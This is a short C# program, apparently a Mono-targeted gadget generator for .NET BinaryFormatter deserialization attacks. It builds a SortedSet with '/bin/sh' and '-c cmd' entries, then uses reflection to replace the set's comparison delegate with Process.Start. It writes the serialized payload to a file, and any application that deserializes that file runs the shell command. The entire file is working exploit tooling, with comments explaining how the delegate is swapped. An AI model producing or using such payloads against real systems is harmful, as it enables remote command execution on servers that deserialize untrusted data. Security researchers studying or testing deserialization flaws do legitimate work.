using System;
using System.Collections.Generic;
using System.Diagnostics;
using System.IO;
using System.Reflection;
using System.Runtime.Serialization.Formatters.Binary;

class GadgetGen3 {
    static void Main(string[] args) {
        string fileName = args[0];    // "/bin/sh"      (lexically LARGER)
        string arguments = args[1];   // "-c cmd"       (lexically SMALLER)
        string outFile = args[2];

        // 1. legit single-cast comparison delegate
        var d = new Comparison<string>(String.Compare);

        // 2. legit graph — real comparer keeps set sorted at build time (no exec)
        var comp = Comparer<string>.Create(d);
        var set = new SortedSet<string>(comp);
        set.Add(fileName);
        set.Add(arguments);

        // 3. confuse AFTER graph built: invocation list -> [Func(Process.Start)]
        var fi = typeof(MulticastDelegate).GetField("delegates", BindingFlags.NonPublic | BindingFlags.Instance);
        fi.SetValue(d, new Delegate[] { new Func<string, string, Process>(Process.Start) });

        // 4. serialize — mono writes ONE DelegateEntry typed Func<string,string,Process>
        var bf = new BinaryFormatter();
        using (var ms = new MemoryStream()) {
            bf.Serialize(ms, set);
            File.WriteAllBytes(outFile, ms.ToArray());
        }
        Console.WriteLine("[+] " + outFile + " (" + new FileInfo(outFile).Length + " bytes)");
    }
}
